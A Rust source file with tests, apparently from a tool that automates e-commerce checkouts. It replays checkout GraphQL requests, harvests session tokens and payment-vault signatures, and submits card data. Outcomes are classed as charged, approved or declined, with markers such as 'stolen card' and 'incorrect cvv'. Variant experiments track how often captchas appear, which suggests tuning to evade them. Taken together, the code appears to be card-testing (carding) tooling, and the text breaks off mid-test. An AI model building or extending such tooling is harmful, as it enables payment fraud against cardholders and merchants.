/// Hard cap on total attempts for one site operation: initial attempt + up
/// to 2 retries. `SiteRetryPolicy::max_attempts` is clamped to `1..=3` and
/// [`retry_site_operation`] also enforces this cap even if the field was
/// constructed directly. No retries or sleeps happen unless a caller invokes
/// [`retry_site_operation`].
pub const DEFAULT_MAX_SITE_ATTEMPTS: usize = 3;

/// Bounded retry policy for a single site operation. `max_attempts` counts
/// the initial attempt plus retries (max 3 total). Default is 3.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct SiteRetryPolicy {
    pub max_attempts: usize,
}

impl SiteRetryPolicy {
    pub fn new(max_attempts: usize) -> Self {
        Self {
            max_attempts: max_attempts.clamp(1, DEFAULT_MAX_SITE_ATTEMPTS),
        }
    }

    pub fn max_attempts(self) -> usize {
        self.max_attempts.clamp(1, DEFAULT_MAX_SITE_ATTEMPTS)
    }

    pub fn max_retries(self) -> usize {
        self.max_attempts().saturating_sub(1)
    }
}

impl Default for SiteRetryPolicy {
    fn default() -> Self {
        Self {
            max_attempts: DEFAULT_MAX_SITE_ATTEMPTS,
        }
    }
}

/// HTTP statuses considered retryable site/infrastructure errors. Listed
/// auth/request-timeout/rate-limit/5xx gateway statuses only; no retry on
/// other 2xx/4xx statuses (business errors are terminal).
pub fn is_retryable_site_status(status: u16) -> bool {
    matches!(status, 401 | 403 | 408 | 425 | 429 | 500 | 502 | 503 | 504)
}

/// Failure classes that are definitive outcomes and must never be retried
/// even if their text also contains a generic retry marker.
const TERMINAL_SITE_TEXT_MARKERS: &[&str] = &[
    "order_placed",
    "order placed",
    "card_declined",
    "card declined",
    "declined",
    "captcha_required",
    "captcha required",
    "checkpoint_required",
    "checkpoint required",
    "insufficient_funds",
    "insufficient funds",
    "approved_only",
    "approved only",
    "approved",
    "payment approved",
    "charge approved",
    "order confirmed",
    "order complete",
    "do not honor",
    "invalid card",
    "invalid_card",
    "stolen card",
    "lost card",
    "expired card",
    "incorrect cvv",
    "incorrect zip",
    "payment declined",
    "transaction declined",
    "issuer declined",
    "3d_secure",
    "3d secure",
    "authentication_required",
];

/// Case-insensitive site/infra error text markers (Go-like patterns). Clear
/// terminal verdicts such as `ORDER_PLACED`, `CARD_DECLINED`,
/// `CAPTCHA_REQUIRED`, `CHECKPOINT_REQUIRED`, `INSUFFICIENT_FUNDS` and
/// approved/declined bank verdicts are excluded and return `false`.
pub fn is_retryable_site_error_text(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    if lower.trim().is_empty() {
        return false;
    }
    if TERMINAL_SITE_TEXT_MARKERS
        .iter()
        .any(|marker| lower.contains(marker))
    {
        return false;
    }
    const RETRYABLE_MARKERS: &[&str] = &[
        "site error",
        "cart add",
        "cart failed",
        "checkout error",
        "tls client",
        "timeout",
        "timed out",
        "throttled",
        "request failed",
        "no product",
        "no sites",
        "invalid json",
        "empty response",
        "html block",
        "http 401",
        "http 403",
        "http 429",
        "http 503",
        "vault",
        "delivery strategy",
        "proxy",
        "submit failed",
        "submit rejected",
        "submitrejected",
        "connection",
        "dial",
        "rate limit",
        "i/o timeout",
        "session token",
        "failed to get session",
        "couldn't complete",
        "checkout:",
        "429",
        "503",
    ];
    RETRYABLE_MARKERS
        .iter()
        .any(|marker| lower.contains(marker))
}

/// Only transient `Error`/`Timeout` run outcomes are retryable. Definitive
/// outcomes (`Declined`, `CaptchaRequired`, `Charged`, `ApprovedOnly`,
/// `Unknown`) are never retried.
pub fn is_retryable_outcome(outcome: RunOutcome) -> bool {
    matches!(outcome, RunOutcome::Error | RunOutcome::Timeout)
}

/// Result of one site operation attempt.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SiteAttemptResult<T> {
    Success(T),
    RetryableError(String),
    TerminalError(String),
}

/// Summary of a caller-invoked bounded retry run.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SiteRetryReport<T> {
    pub result: SiteAttemptResult<T>,
    pub attempts: usize,
    pub retries: usize,
    pub total_delay_ms: u64,
    pub errors: Vec<String>,
}

/// Retry a site operation only on `RetryableError`, with a hard cap of
/// [`DEFAULT_MAX_SITE_ATTEMPTS`] total attempts (initial + up to 2 retries).
/// `operation` receives the zero-based attempt index. Before each retry the
/// deterministic bounded delay from [`bounded_retry_delay_ms`] (using
/// [`PacingConfig::default`] base/cap and a deterministic per-attempt seed) is
/// passed to the injected `sleep_fn`; this function never sleeps directly and
/// performs no I/O. `Success`/`TerminalError` return immediately with no
/// retry or sleep. `errors` records every retryable error detail seen;
/// `retries == attempts - 1`.
pub async fn retry_site_operation<T, F, Fut, S, SFut>(
    policy: SiteRetryPolicy,
    mut operation: F,
    mut sleep_fn: S,
) -> SiteRetryReport<T>
where
    F: FnMut(usize) -> Fut,
    Fut: Future<Output = SiteAttemptResult<T>>,
    S: FnMut(u64) -> SFut,
    SFut: Future<Output = ()>,
{
    let max_attempts = policy.max_attempts();
    let mut attempts = 0usize;
    let mut total_delay_ms = 0u64;
    let mut errors = Vec::new();

    loop {
        let attempt_index = attempts;
        attempts += 1;
        match operation(attempt_index).await {
            SiteAttemptResult::Success(value) => {
                return SiteRetryReport {
                    result: SiteAttemptResult::Success(value),
                    attempts,
                    retries: attempts.saturating_sub(1),
                    total_delay_ms,
                    errors,
                };
            }
            SiteAttemptResult::TerminalError(message) => {
                return SiteRetryReport {
                    result: SiteAttemptResult::TerminalError(message),
                    attempts,
                    retries: attempts.saturating_sub(1),
                    total_delay_ms,
                    errors,
                };
            }
            SiteAttemptResult::RetryableError(message) => {
                errors.push(message.clone());
                if attempts >= max_attempts {
                    return SiteRetryReport {
                        result: SiteAttemptResult::RetryableError(message),
                        attempts,
                        retries: attempts.saturating_sub(1),
                        total_delay_ms,
                        errors,
                    };
                }
                let pacing = PacingConfig::default();
                let delay_ms = bounded_retry_delay_ms(
                    attempt_index as u32,
                    pacing.base_ms,
                    pacing.cap_ms,
                    (attempt_index as u64).wrapping_add(1),
                    None,
                );
                total_delay_ms = total_delay_ms.saturating_add(delay_ms);
                sleep_fn(delay_ms).await;
            }
        }
    }
}

/// Action emitted by the single-change monitor gate.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum ChangeAction {
    BlockedOverconditioned,
    BlockedInvalid,
    ReadyToPromote,
    StopReject,
    ContinueSingleChange,
    Inconclusive,
}

impl ChangeAction {
    pub fn as_str(self) -> &'static str {
        match self {
            ChangeAction::BlockedOverconditioned => "BLOCKED_OVERCONDITIONED",
            ChangeAction::BlockedInvalid => "BLOCKED_INVALID",
            ChangeAction::ReadyToPromote => "READY_TO_PROMOTE",
            ChangeAction::StopReject => "STOP_REJECT",
            ChangeAction::ContinueSingleChange => "CONTINUE_SINGLE_CHANGE",
            ChangeAction::Inconclusive => "INCONCLUSIVE",
        }
    }

    pub fn is_blocked(self) -> bool {
        matches!(
            self,
            ChangeAction::BlockedOverconditioned | ChangeAction::BlockedInvalid
        )
    }
}

impl fmt::Display for ChangeAction {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

/// Result of the single-change monitor gate. Never starts a run.
#[derive(Debug, Clone, PartialEq)]
pub struct ChangeMonitorResult {
    pub variant_id: String,
    pub condition_count: usize,
    pub overconditioned: bool,
    pub validation_errors: Vec<String>,
    pub runs: usize,
    pub captcha_observed_runs: usize,
    pub score: f64,
    pub recommendation: Recommendation,
    pub action: ChangeAction,
}

/// Alias for callers expecting a `ChangeGate` result name.
pub type ChangeGate = ChangeMonitorResult;

fn change_action_for_score(runs: usize, recommendation: Recommendation) -> ChangeAction {
    match recommendation {
        Recommendation::Promote => ChangeAction::ReadyToPromote,
        Recommendation::Reject => ChangeAction::StopReject,
        _ if runs > 0 && runs < MIN_RUNS_FOR_DECISION => ChangeAction::ContinueSingleChange,
        _ => ChangeAction::Inconclusive,
    }
}

/// Monitor one variant against existing run logs without running anything.
/// Invalid variants are blocked first; variants stacking more than
/// [`MAX_RECOMMENDED_CONDITIONS`] conditions are blocked even if their scores
/// look favourable. Only valid single-condition/baseline variants are scored
/// (via [`score_variant`]). Promote -> `ReadyToPromote`, Reject -> `StopReject`,
/// a small non-empty sample (< [`MIN_RUNS_FOR_DECISION`]) ->
/// `ContinueSingleChange`, otherwise `Inconclusive` (including Neutral).
pub fn monitor_variant_change<P: AsRef<Path>>(
    log_path: P,
    variant: &ExperimentVariant,
) -> Result<ChangeMonitorResult> {
    let validation = variant.validate();
    let condition_count = validation.condition_count;
    if !validation.is_valid() {
        return Ok(ChangeMonitorResult {
            variant_id: variant.id.clone(),
            condition_count,
            overconditioned: validation.overconditioned,
            validation_errors: validation.errors,
            runs: 0,
            captcha_observed_runs: 0,
            score: 0.0,
            recommendation: Recommendation::Inconclusive,
            action: ChangeAction::BlockedInvalid,
        });
    }
    if validation.overconditioned || condition_count > MAX_RECOMMENDED_CONDITIONS {
        return Ok(ChangeMonitorResult {
            variant_id: variant.id.clone(),
            condition_count,
            overconditioned: true,
            validation_errors: validation.errors,
            runs: 0,
            captcha_observed_runs: 0,
            score: 0.0,
            recommendation: Recommendation::Inconclusive,
            action: ChangeAction::BlockedOverconditioned,
        });
    }
    let score = score_variant(log_path, &variant.id)?;
    let action = change_action_for_score(score.runs, score.recommendation);
    Ok(ChangeMonitorResult {
        variant_id: variant.id.clone(),
        condition_count,
        overconditioned: validation.overconditioned,
        validation_errors: validation.errors,
        runs: score.runs,
        captcha_observed_runs: score.captcha_observed_runs,
        score: score.score,
        recommendation: score.recommendation,
        action,
    })
}

/// Monitor every variant present in `log_path` using the recorded
/// `active_conditions` count and scores. Any variant with runs containing more
/// than one active condition is blocked (`BlockedOverconditioned`); others use
/// the same action mapping as [`monitor_variant_change`]. Never starts a run.
pub fn monitor_all_variants<P: AsRef<Path>>(log_path: P) -> Result<Vec<ChangeMonitorResult>> {
    let loaded = load_run_log(log_path)?;
    let mut variants: Vec<(String, usize)> = Vec::new();
    for run in &loaded.runs {
        let count = run.active_conditions.len();
        if let Some(entry) = variants
            .iter_mut()
            .find(|(variant_id, _)| variant_id == &run.variant_id)
        {
            entry.1 = entry.1.max(count);
        } else {
            variants.push((run.variant_id.clone(), count));
        }
    }
    let mut results: Vec<ChangeMonitorResult> = variants
        .into_iter()
        .map(|(variant_id, condition_count)| {
            let score = score_runs(&loaded.runs, &variant_id);
            let overconditioned = condition_count > MAX_RECOMMENDED_CONDITIONS;
            let action = if overconditioned {
                ChangeAction::BlockedOverconditioned
            } else {
                change_action_for_score(score.runs, score.recommendation)
            };
            ChangeMonitorResult {
                variant_id,
                condition_count,
                overconditioned,
                validation_errors: Vec::new(),
                runs: score.runs,
                captcha_observed_runs: score.captcha_observed_runs,
                score: score.score,
                recommendation: score.recommendation,
                action,
            }
        })
        .collect();
    results.sort_by(|left, right| {
        right
            .score
            .partial_cmp(&left.score)
            .unwrap_or(std::cmp::Ordering::Equal)
            .then_with(|| left.variant_id.cmp(&right.variant_id))
    });
    Ok(results)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Read as _;
    use std::net::{TcpListener, TcpStream};
    use std::sync::{Arc, Mutex};
    use std::thread;

    #[test]
    fn proposal_bodies_are_gzip_round_trippable_shapes() {
        let ctx = FlowContext::default();
        let body = proposal_request_body(&ctx, ProposalStage::Initial);
        assert_eq!(body["operationName"], "Proposal");
        assert_eq!(body["id"], PROPOSAL_PERSISTED_ID);
        assert!(body.get("query").is_none());
        let compressed = gzip_json_body(&body).expect("gzip");
        assert!(compressed.len() >= 18);
        assert_eq!(&compressed[..2], &[0x1f, 0x8b]);
    }

    #[test]
    fn submit_and_poll_keep_observed_field_names() {
        let ctx = FlowContext::default();
        let submit = submit_request_body(&ctx);
        assert_eq!(submit["operationName"], "SubmitForCompletion");
        assert_eq!(submit["id"], SUBMIT_PERSISTED_ID);
        assert_eq!(
            submit["variables"]["attemptToken"].as_str(),
            Some(ctx.attempt_token.as_str())
        );
        assert_eq!(
            submit["variables"]["analytics"]["pageId"].as_str(),
            Some(ctx.analytics_page_id.as_str())
        );
        let poll = poll_request_body(&ctx);
        assert_eq!(poll["operationName"], "PollForReceipt");
        assert_eq!(poll["id"], POLL_PERSISTED_ID);
        assert_eq!(
            poll["variables"]["receiptId"].as_str(),
            Some(ctx.receipt_id.as_str())
        );
        assert_eq!(
            poll["variables"]["sessionToken"].as_str(),
            Some(ctx.session_token.as_str())
        );
    }

    #[test]
    fn pci_sessions_body_contains_only_placeholder_card_fields() {
        let ctx = FlowContext::default();
        let card = CardInput::default();
        let body = pci_sessions_body(&ctx, &card);
        assert_eq!(body["credit_card"]["number"], "<REDACTED_PAN>");
        assert_eq!(body["credit_card"]["issue_number"], "");
        assert!(body["credit_card"]["start_month"].is_null());
        assert_eq!(
            body["payment_session_scope"].as_str(),
            Some("<REDACTED_TOKEN>")
        );
    }

    fn url(input: &str) -> Url {
        Url::parse(input).expect("valid URL")
    }

    #[test]
    fn cookie_jar_parses_attributes_and_serializes_matching_cookies() {
        let mut jar = CapturedCookieJar::new();
        let add_url = url("https://minky.com/cart/add");
        assert!(jar.apply_set_cookie(
            "cart=abc123; Path=/cart; Secure; HttpOnly; SameSite=Lax",
            &add_url
        ));
        assert!(jar.apply_set_cookie("session=xyz; Domain=.minky.com; Path=/", &add_url));
        assert!(jar.apply_set_cookie("pref=one; Path=/", &add_url));

        let cart_cookie = jar
            .cookies()
            .iter()
            .find(|cookie| cookie.name == "cart")
            .expect("cart cookie");
        assert_eq!(cart_cookie.value, "abc123");
        assert_eq!(cart_cookie.domain, "minky.com");
        assert_eq!(cart_cookie.path, "/cart");
        assert!(cart_cookie.secure);
        assert!(cart_cookie.http_only);
        assert_eq!(cart_cookie.same_site.as_deref(), Some("Lax"));
        assert!(cart_cookie.host_only);

        let session_cookie = jar
            .cookies()
            .iter()
            .find(|cookie| cookie.name == "session")
            .expect("session cookie");
        assert_eq!(session_cookie.domain, "minky.com");
        assert!(!session_cookie.host_only);

        let header = jar
            .cookie_header_for(&url("https://minky.com/cart/items"))
            .expect("matching cookies");
        assert!(header.contains("cart=abc123"));
        assert!(header.contains("session=xyz"));
        assert!(header.contains("pref=one"));

        // Path /cart does not match /cartoon; secure cookie not sent over http.
        let cartoon = jar
            .cookie_header_for(&url("https://minky.com/cartoon"))
            .unwrap();
        assert!(!cartoon.contains("cart=abc123"));
        assert!(cartoon.contains("session=xyz"));
        let insecure = jar
            .cookie_header_for(&url("http://minky.com/cart"))
            .unwrap();
        assert!(!insecure.contains("cart=abc123"));
        assert!(insecure.contains("session=xyz"));
        assert!(jar
            .cookie_header_for(&url("https://other.example/cart"))
            .is_none());

        // Host-only cookies do not match subdomains; Domain cookies do.
        let mut domain_jar = CapturedCookieJar::new();
        domain_jar.apply_set_cookie("hostonly=1; Path=/", &url("https://minky.com/"));
        domain_jar.apply_set_cookie(
            "shared=2; Domain=minky.com; Path=/",
            &url("https://minky.com/"),
        );
        let shared_header = domain_jar
            .cookie_header_for(&url("https://shop.minky.com/"))
            .unwrap();
        assert!(shared_header.contains("shared=2"));
        assert!(!shared_header.contains("hostonly=1"));
    }

    #[test]
    fn cookie_jar_overwrites_and_deletes_by_domain_path_name() {
        let mut jar = CapturedCookieJar::new();
        let base = url("https://minky.com/checkout");
        assert!(jar.apply_set_cookie("sid=old; Path=/", &base));
        assert!(jar.apply_set_cookie("sid=new; Path=/", &base));
        let sid_cookies: Vec<_> = jar
            .cookies()
            .iter()
            .filter(|cookie| cookie.name == "sid")
            .collect();
        assert_eq!(sid_cookies.len(), 1);
        assert_eq!(sid_cookies[0].value, "new");

        assert!(jar.apply_set_cookie("sid=scoped; Path=/checkout", &base));
        assert_eq!(
            jar.cookies()
                .iter()
                .filter(|cookie| cookie.name == "sid")
                .count(),
            2
        );

        assert!(jar.apply_set_cookie("sid=; Path=/; Max-Age=0", &base));
        assert!(jar
            .cookies()
            .iter()
            .all(|cookie| !(cookie.name == "sid" && cookie.path == "/")));
        assert!(jar
            .cookies()
            .iter()
            .any(|cookie| cookie.name == "sid" && cookie.path == "/checkout"));

        assert!(jar.apply_set_cookie("sid=gone; Path=/checkout; Max-Age=-1", &base));
        assert!(jar.cookies().iter().all(|cookie| cookie.name != "sid"));

        assert!(jar.apply_set_cookie(
            "exp=1; Path=/; Expires=Thu, 01 Jan 1970 00:00:00 GMT",
            &base
        ));
        assert!(jar.cookies().iter().all(|cookie| cookie.name != "exp"));

        assert!(jar.apply_set_cookie(
            "future=ok; Path=/; Expires=Wed, 01 Jan 2099 00:00:00 GMT",
            &base
        ));
        assert!(jar
            .cookie_header_for(&url("https://minky.com/"))
            .unwrap()
            .contains("future=ok"));
        assert!(jar.apply_set_cookie("future=; Path=/; Max-Age=0", &base));
        assert!(jar.cookies().iter().all(|cookie| cookie.name != "future"));

        // Default path follows RFC 6265 directory semantics.
        let mut default_path_jar = CapturedCookieJar::new();
        default_path_jar.apply_set_cookie("dp=1", &url("https://minky.com/cart/add"));
        assert_eq!(default_path_jar.cookies()[0].path, "/cart");
        default_path_jar.apply_set_cookie("root=1", &url("https://minky.com/cart"));
        assert_eq!(
            default_path_jar
                .cookies()
                .iter()
                .find(|cookie| cookie.name == "root")
                .unwrap()
                .path,
            "/"
        );
    }

    #[test]
    fn cookie_jar_rejects_overbroad_domains_and_ip_domain_leaks() {
        let mut jar = CapturedCookieJar::new();
        let minky = url("https://minky.com/checkout");
        assert!(!jar.apply_set_cookie("bad=1; Domain=com; Path=/", &minky));
        assert!(jar.is_empty());
        assert!(!jar.apply_set_cookie("bad=2; Domain=evil.com; Path=/", &minky));
        assert!(jar.is_empty());
        assert!(jar.apply_set_cookie("good=1; Domain=minky.com; Path=/", &minky));
        assert!(jar
            .cookie_header_for(&url("https://shop.minky.com/"))
            .unwrap()
            .contains("good=1"));
        assert!(jar
            .cookie_header_for(&url("https://notminky.com/"))
            .is_none());
        assert!(jar.cookie_header_for(&url("https://minky.co/")).is_none());

        let mut host_only_jar = CapturedCookieJar::new();
        host_only_jar.apply_set_cookie("ho=1; Path=/", &minky);
        assert!(host_only_jar
            .cookie_header_for(&url("https://shop.minky.com/"))
            .is_none());

        let mut ip_jar = CapturedCookieJar::new();
        let ip_url = url("http://127.0.0.1:8080/");
        assert!(!ip_jar.apply_set_cookie("ip=1; Domain=0.1; Path=/", &ip_url));
        assert!(ip_jar.is_empty());
        assert!(!ip_jar.apply_set_cookie("ip=2; Domain=127.0.0.2; Path=/", &ip_url));
        assert!(ip_jar.is_empty());
        assert!(ip_jar.apply_set_cookie("ip=3; Domain=127.0.0.1; Path=/", &ip_url));
        assert!(ip_jar
            .cookie_header_for(&url("http://127.0.0.1/"))
            .unwrap()
            .contains("ip=3"));
        assert!(ip_jar
            .cookie_header_for(&url("http://127.0.0.2/"))
            .is_none());
    }

    #[test]
    fn cookie_debug_and_display_redact_values() {
        let mut jar = CapturedCookieJar::new();
        jar.apply_set_cookie(
            "auth=super-secret-cookie-value; Path=/; HttpOnly",
            &url("https://minky.com/"),
        );
        let cookie = &jar.cookies()[0];
        assert!(format!("{cookie:?}").contains("<redacted>"));
        assert!(!format!("{cookie:?}").contains("super-secret-cookie-value"));
        assert!(!format!("{cookie}").contains("super-secret-cookie-value"));
        assert!(!format!("{jar:?}").contains("super-secret-cookie-value"));
        assert!(!format!("{jar}").contains("super-secret-cookie-value"));
        let redacted = jar.redacted_cookies();
        assert_eq!(redacted.len(), 1);
        assert_eq!(redacted[0].name, "auth");
        assert!(!format!("{redacted:?}").contains("super-secret-cookie-value"));
    }

    #[test]
    fn dynamic_headers_capture_cookies_session_build_and_override_placeholder() {
        let mut session = DynamicSession::new(FlowContext::default()).expect("client");
        let request_url = url("https://minky.com/cart");
        let mut headers = HeaderMap::new();
        headers.insert(
            "set-cookie",
            HeaderValue::from_static("sid=dynamic-cookie; Path=/; HttpOnly"),
        );
        headers.append(
            "set-cookie",
            HeaderValue::from_static("cart=line-items; Path=/"),
        );
        headers.insert(
            "x-checkout-one-session-token",
            HeaderValue::from_static("dynamic-session-token"),
        );
        headers.insert(
            "x-checkout-web-build-id",
            HeaderValue::from_static("dynamic-build-id-123"),
        );
        headers.insert("location", HeaderValue::from_static("/checkouts/cn/chk_1"));
        let summary = session.capture_response_headers(&request_url, &headers);
        assert_eq!(summary.set_cookie_applied, 2);
        assert!(summary.captured_session_token);
        assert!(summary.captured_build_id);
        assert_eq!(summary.location.as_deref(), Some("/checkouts/cn/chk_1"));
        assert_eq!(session.ctx().session_token, "dynamic-session-token");
        assert_eq!(session.ctx().checkout_build_id, "dynamic-build-id-123");
        assert_eq!(
            session.captured_fields().commit_sha.as_deref(),
            Some("dynamic-build-id-123")
        );

        let jar_header = session
            .jar()
            .cookie_header_for(&url("https://minky.com/cart/add"))
            .expect("captured cookies");
        assert!(jar_header.contains("sid=dynamic-cookie"));
        assert!(jar_header.contains("cart=line-items"));

        let mut request_headers = HeaderMap::new();
        request_headers.insert("cookie", HeaderValue::from_static("<REDACTED_COOKIE>"));
        session
            .apply_cookie_header(&mut request_headers, &url("https://minky.com/cart/add"))
            .unwrap();
        let injected = request_headers.get("cookie").unwrap().to_str().unwrap();
        assert!(!injected.contains("REDACTED_COOKIE"));
        assert!(injected.contains("sid=dynamic-cookie"));

        // Empty jar removes the fixture placeholder but preserves an explicit
        // non-placeholder caller cookie.
        let plain = DynamicSession::new(FlowContext::default()).expect("client");
        let mut fixture_headers = HeaderMap::new();
        fixture_headers.insert("cookie", HeaderValue::from_static("<REDACTED_COOKIE>"));
        plain
            .apply_cookie_header(&mut fixture_headers, &request_url)
            .unwrap();
        assert!(fixture_headers.get("cookie").is_none());

        let (_, mut hcaptcha_headers, _) =
            hcaptcha_checksiteconfig_request_parts(plain.ctx()).unwrap();
        assert_eq!(
            hcaptcha_headers.get("cookie").unwrap().to_str().unwrap(),
            "<REDACTED_COOKIE>"
        );
        plain
            .apply_cookie_header(
                &mut hcaptcha_headers,
                &url("https://api.hcaptcha.com/checksiteconfig"),
            )
            .unwrap();
        assert!(hcaptcha_headers.get("cookie").is_none());

        let mut explicit_headers = HeaderMap::new();
        explicit_headers.insert("cookie", HeaderValue::from_static("caller=kept"));
        plain
            .apply_cookie_header(&mut explicit_headers, &request_url)
            .unwrap();
        assert_eq!(
            explicit_headers.get("cookie").unwrap().to_str().unwrap(),
            "caller=kept"
        );

        // Empty jar with non-matching captured cookies omits the header.
        let mut other_domain = DynamicSession::new(FlowContext::default()).expect("client");
        let mut other_headers = HeaderMap::new();
        other_headers.insert(
            "set-cookie",
            HeaderValue::from_static("other=1; Domain=other.example; Path=/"),
        );
        other_domain.capture_response_headers(&url("https://other.example/"), &other_headers);
        let mut placeholder_headers = HeaderMap::new();
        placeholder_headers.insert("cookie", HeaderValue::from_static("<REDACTED_COOKIE>"));
        other_domain
            .apply_cookie_header(&mut placeholder_headers, &request_url)
            .unwrap();
        assert!(placeholder_headers.get("cookie").is_none());
    }

    #[test]
    fn checkout_url_capture_extracts_id_and_query_fields() {
        let mut session = DynamicSession::new(FlowContext::default()).expect("client");
        session.capture_checkout_url(&url(
            "https://minky.com/checkouts/cn/chk_abc123/en-gb?_r=token_r&rctx=ctx_value&token=url_token&skip_shop_pay=true",
        ));
        assert_eq!(session.ctx().checkout_id, "chk_abc123");
        assert_eq!(session.ctx().checkout_token_param, "token_r");
        assert_eq!(session.ctx().rctx, "ctx_value");
        assert_eq!(
            session.captured_fields().checkout_url_token.as_deref(),
            Some("url_token")
        );
        assert_eq!(
            session.captured_fields().checkout_id.as_deref(),
            Some("chk_abc123")
        );
        assert!(session
            .captured_fields()
            .checkout_url
            .as_deref()
            .unwrap()
            .contains("/checkouts/cn/chk_abc123/en-gb"));
        assert!(session
            .ctx()
            .checkout_referer()
            .contains("/checkouts/cn/chk_abc123/en-gb?_r=token_r"));
        assert!(session.ctx().checkout_referer().contains("rctx=ctx_value"));

        // GraphQL responses under /checkouts/... must not clobber checkout_url.
        session.capture_response_headers(
            &url(
                "https://minky.com/checkouts/internal/graphql/persisted?operationName=Proposal&token=secret",
            ),
            &HeaderMap::new(),
        );
        let checkout_url = session
            .captured_fields()
            .checkout_url
            .as_deref()
            .expect("checkout url");
        assert!(checkout_url.contains("/checkouts/cn/chk_abc123/en-gb"));
        assert!(!checkout_url.contains("graphql"));
        assert_eq!(
            session.captured_fields().final_url.as_deref(),
            Some("https://minky.com/checkouts/internal/graphql/persisted?operationName=Proposal&token=secret")
        );

        let mut token_only = DynamicSession::new(FlowContext::default()).expect("client");
        token_only.capture_checkout_url(&url("https://minky.com/checkouts/cn/chk_only?token=solo"));
        assert_eq!(token_only.ctx().checkout_id, "chk_only");
        assert_eq!(token_only.ctx().checkout_token_param, "solo");
    }

    #[test]
    fn checkout_html_capture_decodes_entities_and_extracts_dynamic_ids() {
        let mut session = DynamicSession::new(FlowContext::default()).expect("client");
        let html = "<script>window.__BOOT__ = {&quot;serialized-sessionToken&quot;:&quot;html-session-token&quot;,&quot;queueToken&quot;:&quot;html-queue-token&quot;,&quot;stableId&quot;:&quot;html-stable-id&quot;,&quot;commitSha&quot;:&quot;abcdef1234567890abcdef1234567890abcdef12&quot;,&quot;sourceToken&quot;:&quot;html-source-token&quot;,&quot;x-checkout-cardsink-caller-identification-signature&quot;:&quot;html-cardsink-signature&quot;,&quot;hostedFieldsUrl&quot;:&quot;https://checkout.pci.shopifyinc.com/build/f123abc/hosted_fields.html?x=1&amp;y=2&quot;,&quot;pciSessionsUrl&quot;:&quot;https://checkout.pci.shopifyinc.com/sessions&quot;,&quot;vaultDomain&quot;:&quot;vault.shopify.com&quot;,&quot;currencyCode&quot;:&quot;USD&quot;};</script>";
        session.capture_checkout_html(html);
        assert_eq!(session.ctx().session_token, "html-session-token");
        assert_eq!(session.ctx().queue_token, "html-queue-token");
        assert_eq!(session.ctx().stable_id, "html-stable-id");
        assert_eq!(
            session.ctx().checkout_build_id,
            "abcdef1234567890abcdef1234567890abcdef12"
        );
        assert_eq!(
            session.captured_fields().source_token.as_deref(),
            Some("html-source-token")
        );
        assert_eq!(
            session.ctx().identification_signature,
            "html-cardsink-signature"
        );
        assert_eq!(
            session.captured_fields().hosted_fields_url.as_deref(),
            Some("https://checkout.pci.shopifyinc.com/build/f123abc/hosted_fields.html?x=1&y=2")
        );
        assert_eq!(
            session.captured_fields().pci_sessions_url.as_deref(),
            Some("https://checkout.pci.shopifyinc.com/sessions")
        );
        assert_eq!(session.ctx().pci_host, "checkout.pci.shopifyinc.com");
        assert_eq!(session.ctx().pci_build_segment, "f123abc");
        assert_eq!(
            session.ctx().pci_base_url(),
            "https://checkout.pci.shopifyinc.com/build/f123abc"
        );
        assert_eq!(
            session.captured_fields().vault_domain.as_deref(),
            Some("vault.shopify.com")
        );
        assert_eq!(session.ctx().payment_session_scope, "vault.shopify.com");
        assert_eq!(session.ctx().currency, "USD");

        let mut data_attr = DynamicSession::new(FlowContext::default()).expect("client");
        data_attr.capture_checkout_html(
            r#"<div data-session-token="attr-session-token" data-queue-token="attr-queue"></div>"#,
        );
        assert_eq!(data_attr.ctx().session_token, "attr-session-token");
        assert_eq!(data_attr.ctx().queue_token, "attr-queue");

        // Live Go pattern: hostedFieldsUrl followed by a nearby "domain" key.
        let mut hosted_pattern = DynamicSession::new(FlowContext::default()).expect("client");
        hosted_pattern.capture_checkout_html(
            r#"{"hostedFieldsUrl":"https://checkout.pci.shopifyinc.com/build/abc1234/hosted_fields.html","domain":"vault.shopify.com","currency":"GBP"}"#,
        );
        assert_eq!(
            hosted_pattern.captured_fields().vault_domain.as_deref(),
            Some("vault.shopify.com")
        );
        assert_eq!(
            hosted_pattern.ctx().payment_session_scope,
            "vault.shopify.com"
        );
        assert_eq!(hosted_pattern.ctx().pci_build_segment, "abc1234");
        assert_eq!(
            hosted_pattern.captured_fields().pci_sessions_url.as_deref(),
            Some("https://checkout.pci.shopifyinc.com/sessions")
        );
    }

    #[test]
    fn checkout_html_meta_tags_signatures_fallbacks_and_currency_priority() {
        // Meta-tag serialized tokens with &quot; wrapping.
        let mut meta = DynamicSession::new_default().expect("client");
        meta.capture_checkout_html(
            r#"<html><head><meta name="serialized-sessionToken" content="&quot;meta-session-token&quot;"><meta name="serialized-sourceToken" content="meta-source-token"></head></html>"#,
        );
        assert_eq!(meta.ctx().session_token, "meta-session-token");
        assert_eq!(
            meta.captured_fields().source_token.as_deref(),
            Some("meta-source-token")
        );

        // Attribute order, single quotes and plain content.
        let mut meta_plain = DynamicSession::new_default().expect("client");
        meta_plain.capture_checkout_html(
            r#"<meta content='meta-plain-session' name='serialized-sessionToken'><meta content="meta-source-plain" name="serialized-sourceToken">"#,
        );
        assert_eq!(meta_plain.ctx().session_token, "meta-plain-session");
        assert_eq!(
            meta_plain.captured_fields().source_token.as_deref(),
            Some("meta-source-plain")
        );

        let mut meta_single = DynamicSession::new_default().expect("client");
        meta_single.capture_checkout_html(
            r#"<meta name='serialized-sessionToken' content='&quot;single-meta-session&quot;'>"#,
        );
        assert_eq!(meta_single.ctx().session_token, "single-meta-session");

        // Live mixed-case signature keys.
        let mut signature = DynamicSession::new_default().expect("client");
        signature.capture_checkout_html(
            r#"<script>var cfg = {"checkoutCardsinkCallerIdentificationSignature":"live-camel-signature"};</script>"#,
        );
        assert_eq!(
            signature.ctx().identification_signature,
            "live-camel-signature"
        );
        signature.capture_checkout_html(
            r#"{"CardsinkCallerIdentificationSignature":"live-cap-signature"}"#,
        );
        assert_eq!(
            signature.ctx().identification_signature,
            "live-cap-signature"
        );

        // Generic token/checkoutToken must not overwrite a non-placeholder
        // token already captured from headers or explicit HTML keys.
        let mut from_header = DynamicSession::new_default().expect("client");
        let mut headers = HeaderMap::new();
        headers.insert(
            "x-checkout-one-session-token",
